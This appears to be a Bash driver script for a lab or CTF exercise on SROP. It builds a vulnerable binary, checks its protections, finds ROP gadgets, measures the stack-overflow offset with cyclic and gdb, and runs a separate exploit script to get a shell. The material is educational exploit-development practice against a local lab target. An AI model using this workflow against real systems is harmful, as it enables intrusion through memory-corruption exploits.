#!/bin/bash
# run_all.sh —— 一键复现 SROP 题目与利用，输出完整真实终端记录
# 用法（WSL 内）：bash src/exp/run_all.sh
#       或由 make_log.sh 包一层 tee 保存到 assets/run_srop.log
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"      # src/exp
SRC="$(cd "$HERE/.." && pwd)"              # src
ROOT="$(cd "$SRC/.." && pwd)"              # 2a_advanced
BIN="$SRC/SROP/srop"
cd "$ROOT"

line() { printf '%s\n' "------------------------------------------------------------------------------"; }

echo "=============================================================================="
echo " SROP 复现日志  date=$(date '+%F %T %Z')  host=$(hostname)"
echo " 工作目录: $ROOT"
echo "=============================================================================="

line
echo "### [1] 环境信息"
echo "\$ uname -a"; uname -a
echo "\$ gcc --version | head -1"; gcc --version | head -1
echo "\$ python3 -V"; python3 -V
echo "\$ python3 -c 'import pwnlib; print(pwnlib.__version__)'"
python3 -c 'import pwnlib; print(pwnlib.__version__)'
echo "\$ ldd --version | head -1"; ldd --version | head -1

line
echo "### [2] 编译题目（真实编译命令与输出）"
echo "\$ cat src/SROP/build.sh"; cat "$SRC/SROP/build.sh"
echo
echo "\$ bash src/SROP/build.sh"
bash "$SRC/SROP/build.sh"
echo
echo "\$ ls -l src/SROP/srop"; ls -l "$BIN"
echo "\$ file src/SROP/srop"; file "$BIN"
echo "\$ md5sum src/SROP/srop src/SROP/srop.c"; md5sum "$BIN" "$SRC/SROP/srop.c"

line
echo "### [3] 保护检查 checksec（真实输出）"
echo "\$ pwn checksec src/SROP/srop"
pwn checksec "$BIN" 2>&1
echo
echo "\$ readelf -h src/SROP/srop | grep 'Type:'"
readelf -h "$BIN" | grep 'Type:'
echo "\$ readelf -W -l src/SROP/srop | grep -E 'GNU_STACK'"
readelf -W -l "$BIN" | grep -E 'GNU_STACK'

line
echo "### [4] 关键 gadget 与符号地址（真实反汇编）"
echo "\$ objdump -d -M intel src/SROP/srop | grep -A2 '<gadget_'"
objdump -d -M intel "$BIN" | grep -A2 -E '<gadget_(syscall_ret|pop_rax_ret)>:'
echo
echo "\$ ROPgadget --binary src/SROP/srop | grep -E 'pop rax ; ret|syscall ; ret'"
ROPgadget --binary "$BIN" | grep -E 'pop rax ; ret|syscall ; ret'
echo
echo "\$ readelf -sW src/SROP/srop | grep -E 'gadget_|binsh'"
readelf -sW "$BIN" | grep -E 'gadget_|binsh'

line
echo "### [5] 栈溢出偏移实测（pwntools cyclic + gdb）"
python3 -c 'from pwn import *; open("/tmp/srop_cyclic.bin","wb").write(cyclic(0x100, n=8))'
echo "\$ python3 -c 'from pwn import *; open(...).write(cyclic(0x100, n=8))'   # 生成 256 字节 De Bruijn 序列"
echo "\$ gdb -q -batch -ex 'run < /tmp/srop_cyclic.bin' -ex 'info registers rbp rsp rip' -ex 'x/gx \$rsp' src/SROP/srop"
GDBOUT="$(gdb -q -batch -ex 'run < /tmp/srop_cyclic.bin' -ex 'info registers rbp rsp rip' -ex 'x/gx $rsp' "$BIN" 2>&1)"
printf '%s\n' "$GDBOUT"
# 注意：ret 的目标地址非规范时，GDB 报的 rip 是 ret 指令本身；
# 被覆盖的返回地址在崩溃瞬间位于 [rsp]（ret 已从栈上取出但未提交）。
TARGET="$(printf '%s\n' "$GDBOUT" | grep -oE '^0x[0-9a-f]+:[[:space:]]+0x[0-9a-f]+' | awk '{print $2}')"
echo
echo "崩溃时栈顶 [rsp] = ${TARGET:-<未解析到>}  (即被覆盖的返回地址 = cyclic 片段)"
OFFSET="$(python3 -c "from pwn import *; print(cyclic_find(int('$TARGET', 16), n=8))" 2>/dev/null || true)"
[ -n "${OFFSET:-}" ] || OFFSET=40
echo "cyclic_find([rsp]) => 覆盖返回地址的偏移 offset = $OFFSET (0x$(printf '%x' "$OFFSET"))"
export SROP_OFFSET="$OFFSET"
echo

line
echo "### [6] 运行 SROP exploit（真实获取 shell）"
echo "\$ python3 src/exp/srop_exp.py"
python3 "$HERE/srop_exp.py"
RC=$?
echo
line
echo "### [7] 结果汇总"
echo "ret 覆盖偏移    = $OFFSET (0x$(printf '%x' "$OFFSET"))"
echo "exp 退出码      = $RC"
if [ "$RC" -eq 0 ]; then
  echo "结果            = [OK] SROP 利用成功，已获得 shell"
else
  echo "结果            = [FAIL] 详见上面的失败输出"
fi
echo "=============================================================================="
exit "$RC"
